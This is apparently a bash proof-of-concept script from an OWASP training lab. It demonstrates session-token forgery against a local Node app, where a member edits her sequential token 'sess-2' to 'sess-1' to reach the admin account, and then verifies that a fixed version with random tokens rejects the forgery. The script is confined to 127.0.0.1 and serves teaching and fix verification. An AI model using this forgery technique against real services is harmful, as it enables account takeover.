#!/usr/bin/env bash
# ARES OWASP Lab 003 — Predictable Session Tokens — reproducible PoC
# Observable side effect: Mallory logs in, gets token "sess-2", edits it to
# "sess-1", and /api/me returns the ADMIN account. Fixed = 401 for forged token.
# Scope: 127.0.0.1 only. Idempotent.
set -euo pipefail
cd "$(dirname "$0")"
PORT="${PORT:-4003}"
BASE="http://127.0.0.1:${PORT}"
SRV_PID=""
cleanup() { [ -n "$SRV_PID" ] && kill "$SRV_PID" 2>/dev/null; wait 2>/dev/null || true; }
trap cleanup EXIT
wait_up() { for _ in $(seq 1 50); do curl -s -o /dev/null -X POST "$BASE/api/login" -d '{}' && return 0; sleep 0.1; done; return 1; }
start() { PORT="$PORT" node "$1/app.js" >/tmp/ares003_"$1".log 2>&1 & SRV_PID=$!; wait_up || { cat /tmp/ares003_"$1".log; exit 1; }; }
stop() { kill "$SRV_PID" 2>/dev/null || true; wait "$SRV_PID" 2>/dev/null || true; SRV_PID=""; sleep 0.3; }

echo "== [VULNERABLE] src/app.js =="
start src
echo "-- Mallory (member) logs in:"
TOK=$(curl -s -X POST "$BASE/api/login" -H 'Content-Type: application/json' \
  -d '{"email":"mallory@acme.test","password":"mallory-pw"}' | sed -n 's/.*"token":"\([^"]*\)".*/\1/p')
echo "   issued token = $TOK   (note the sequential id)"
echo "-- Forge the admin token by decrementing the id -> sess-1:"
ATTACK=$(curl -s "$BASE/api/me" -H 'Authorization: Bearer sess-1')
echo "   /api/me with sess-1 => $ATTACK"
if echo "$ATTACK" | grep -q '"role":"admin"'; then
  echo ">>> SESSION FORGERY CONFIRMED: forged sess-1 == admin account."
else
  echo ">>> not reproduced"; exit 1
fi
stop

echo
echo "== [FIXED] fixed/app.js =="
start fixed
echo "-- Mallory logs in; token is now 256-bit random:"
TOK=$(curl -s -X POST "$BASE/api/login" -H 'Content-Type: application/json' \
  -d '{"email":"mallory@acme.test","password":"mallory-pw"}' | sed -n 's/.*"token":"\([^"]*\)".*/\1/p')
echo "   issued token = $TOK"
echo "-- Attempt the old forgery (sess-1):"
DEF=$(curl -s -w ' [HTTP %{http_code}]' "$BASE/api/me" -H 'Authorization: Bearer sess-1')
echo "   /api/me with sess-1 => $DEF"
echo "-- Mallory's real token still resolves to her own (member) account:"
curl -s "$BASE/api/me" -H "Authorization: Bearer $TOK"; echo
if echo "$DEF" | grep -q 'no session'; then
  echo ">>> FIX VERIFIED: forged/guessed token rejected; only issued tokens work."
else
  echo ">>> FIX FAILED"; exit 1
fi
